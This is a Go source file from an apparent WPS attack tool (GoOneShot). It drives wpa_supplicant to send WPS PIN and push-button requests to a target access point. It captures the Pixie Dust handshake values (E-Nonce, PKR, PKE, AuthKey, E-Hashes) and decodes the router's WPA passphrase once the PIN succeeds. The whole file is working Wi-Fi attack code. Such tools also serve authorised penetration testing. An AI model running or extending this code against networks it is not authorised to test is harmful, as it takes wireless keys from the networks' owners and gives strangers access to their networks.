// Package attack wires wps/wpas/pixie/report into WPS attack scenarios.
package attack

import (
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"GoOneShot/internal/pixie"
	"GoOneShot/internal/wpas"
	"GoOneShot/internal/wps"
)

// Companion is the main worker: drives wpa_supplicant and runs attacks.
type Companion struct {
	iface      string
	saveResult bool
	printDebug bool
	bssid      string

	tempdir    string
	tempconf   string
	socketFile string

	proc   *wpas.Process
	client *wpas.Client

	pixie      *pixie.Data
	status     *ConnectionStatus
	bruteforce *BruteforceStatus

	sessionsDir string
	pixiewpsDir string
	reportsDir  string

	gen     *wps.Generator
	lastPwr string
}

// New creates and initializes a Companion (starts wpa_supplicant).
func New(iface string, saveResult, printDebug bool, bssid string) (*Companion, error) {
	c := &Companion{
		iface:      iface,
		saveResult: saveResult,
		printDebug: printDebug,
		bssid:      bssid,
		lastPwr:    "0",
	}

	var err error
	c.tempdir, err = os.MkdirTemp("", "oneshot")
	if err != nil {
		return nil, err
	}
	confFile, err := os.CreateTemp("", "*.conf")
	if err != nil {
		return nil, err
	}
	fmt.Fprintf(confFile, "ctrl_interface=%s\nctrl_interface_group=root\nupdate_config=1\n", c.tempdir)
	c.tempconf = confFile.Name()
	confFile.Close()

	ctrlPath := filepath.Join(c.tempdir, iface)
	if c.proc, err = wpas.Start(iface, c.tempconf, ctrlPath); err != nil {
		return nil, err
	}

	c.socketFile = filepath.Join(os.TempDir(), fmt.Sprintf("oneshot_%d", time.Now().UnixNano()))
	if c.client, err = wpas.DialUnixgram(c.socketFile, ctrlPath); err != nil {
		return nil, err
	}

	c.pixie = &pixie.Data{}
	c.status = &ConnectionStatus{}

	home, _ := os.UserHomeDir()
	c.sessionsDir = filepath.Join(home, ".OneShot", "sessions")
	c.pixiewpsDir = filepath.Join(home, ".OneShot", "pixiewps")
	cwd, _ := os.Getwd()
	c.reportsDir = filepath.Join(cwd, "reports")
	os.MkdirAll(c.sessionsDir, 0o755)
	os.MkdirAll(c.pixiewpsDir, 0o755)

	c.gen = wps.New()
	return c, nil
}

func explainWpasNotOkStatus(command, respond string) string {
	if strings.HasPrefix(command, "WPS_REG") || strings.HasPrefix(command, "WPS_PBC") {
		if respond == "UNKNOWN COMMAND" {
			return "[!] It looks like your wpa_supplicant is compiled without WPS protocol support. " +
				"Please build wpa_supplicant with WPS support (\"CONFIG_WPS=y\")"
		}
	}
	return "[!] Something went wrong — check out debug log"
}

// wpsConnection runs one WPS transaction, reading events from wpa_supplicant.
func (c *Companion) wpsConnection(bssid, pin string, pixiemode, pbcMode, verbose bool) {
	c.pixie.Clear()
	c.status.Clear()
	c.proc.CleanPipe()

	var cmd string
	if pbcMode {
		if bssid != "" {
			fmt.Printf("[*] Starting WPS push button connection to %s…\n", bssid)
			cmd = "WPS_PBC " + bssid
		} else {
			fmt.Println("[*] Starting WPS push button connection…")
			cmd = "WPS_PBC"
		}
	} else {
		fmt.Printf("[*] Trying PIN '%s'…\n", pin)
		cmd = "WPS_REG " + bssid + " " + pin
	}

	r := c.client.SendReceive(cmd)
	if !strings.Contains(r, "OK") {
		c.status.Status = "WPS_FAIL"
		fmt.Println(explainWpasNotOkStatus(cmd, r))
		return
	}

	target := strings.ToLower(bssid)
	for {
		line, ok := c.proc.ReadLine()
		if !ok {
			break
		}
		if verbose {
			fmt.Fprintln(os.Stderr, line)
		}
		c.applyEvent(wpas.Parse(line, c.iface, c.bssid, target, pbcMode), pixiemode)
		if c.status.Status == "WSC_NACK" ||
			c.status.Status == "GOT_PSK" ||
			c.status.Status == "WPS_FAIL" {
			break
		}
	}

	c.client.Send("WPS_CANCEL")
}

// applyEvent updates state and prints progress for an event.
func (c *Companion) applyEvent(ev wpas.Event, pixiemode bool) {
	switch ev.Type {
	case wpas.EvBuildingM:
		c.status.LastMMsg = ev.N
		c.printWithIndicators("*", fmt.Sprintf("Sending WPS Message M%d…", ev.N))
	case wpas.EvReceivedM:
		c.status.LastMMsg = ev.N
		c.printWithIndicators("*", fmt.Sprintf("Received WPS Message M%d", ev.N))
		if ev.N == 5 {
			fmt.Println("[+] The first half of the PIN is valid")
		}
	case wpas.EvWSCNack:
		c.status.Status = "WSC_NACK"
		c.printWithIndicators("*", "Received WSC NACK")
		fmt.Println("[-] Error: wrong PIN code")
	case wpas.EvENonce:
		c.pixie.ENonce = ev.Hex
		if pixiemode {
			fmt.Printf("[P] E-Nonce: %s\n", ev.Hex)
		}
	case wpas.EvPKR:
		c.pixie.PKR = ev.Hex
		if pixiemode {
			fmt.Printf("[P] PKR: %s\n", ev.Hex)
		}
	case wpas.EvPKE:
		c.pixie.PKE = ev.Hex
		if pixiemode {
			fmt.Printf("[P] PKE: %s\n", ev.Hex)
		}
	case wpas.EvAuthKey:
		c.pixie.AuthKey = ev.Hex
		if pixiemode {
			fmt.Printf("[P] AuthKey: %s\n", ev.Hex)
		}
	case wpas.EvEHash1:
		c.pixie.EHash1 = ev.Hex
		if pixiemode {
			fmt.Printf("[P] E-Hash1: %s\n", ev.Hex)
		}
	case wpas.EvEHash2:
		c.pixie.EHash2 = ev.Hex
		if pixiemode {
			fmt.Printf("[P] E-Hash2: %s\n", ev.Hex)
		}
	case wpas.EvNetworkKey:
		c.status.Status = "GOT_PSK"
		if b, err := hex.DecodeString(ev.Hex); err == nil {
			c.status.WpaPsk = string(b)
		}
	case wpas.EvScanning:
		c.status.Status = "scanning"
		c.printWithIndicators("*", "Scanning…")
	case wpas.EvWPSFail:
		if c.status.Status != "" {
			c.status.Status = "WPS_FAIL"
			fmt.Println("[-] wpa_supplicant returned WPS-FAIL")
		}
	case wpas.EvAuthenticating:
		c.status.Status = "authenticating"
		if ev.SSID != "" {
			c.status.Essid = ev.SSID
		}
		c.printWithIndicators("*", "Authenticating…")
	case wpas.EvAuthenticated:
		c.printWithIndicators("*", "Authenticated")
	case wpas.EvAssociating:
		c.status.Status = "associating"
		if ev.SSID != "" {
			c.status.Essid = ev.SSID
		}
		c.printWithIndicators("*", "Associating with AP…")
	case wpas.EvAssociated:
		if c.status.Essid != "" {
			c.printWithIndicators("+", fmt.Sprintf("Associated with %s (ESSID: %s)", ev.BSSID, c.status.Essid))
		} else {
			c.printWithIndicators("+", fmt.Sprintf("Associated with %s", ev.BSSID))
		}
	case wpas.EvEapolStart:
		c.status.Status = "eapol_start"
		c.printWithIndicators("*", "Sending EAPOL Start…")
	case wpas.EvIdentityRequest:
		c.printWithIndicators("*", "Received Identity Request")
	case wpas.EvIdentityResponse:
		c.printWithIndicators("*", "Sending Identity Response…")
	case wpas.EvSignalSelf:
		c.lastPwr = ev.Signal
	case wpas.EvSelectedBSS:
		c.status.Bssid = ev.BSSID
		fmt.Printf("[*] Selected AP: %s\n", ev.BSSID)
	case wpas.EvSignalOther:
		if ev.Noise != "" {
			fmt.Printf("[i] Current signal: %s, noise: %s\n", ev.Signal, ev.Noise)
		} else {
			fmt.Printf("[i] Current signal: %s\n", ev.Signal)
		}
	}
}

func (c *Companion) printWithIndicators(level, msg string) {
	fmt.Printf("[%s] [%s] %s\n", level, c.lastPwr, msg)
}

// Cleanup releases resources (process, socket, temp files).
func (c *Companion) Cleanup() {
	if c.client != nil {
		c.client.Close()
	}
	if c.proc != nil {
		c.proc.Stop()
	}
	os.Remove(c.socketFile)
	os.RemoveAll(c.tempdir)
	os.Remove(c.tempconf)
}
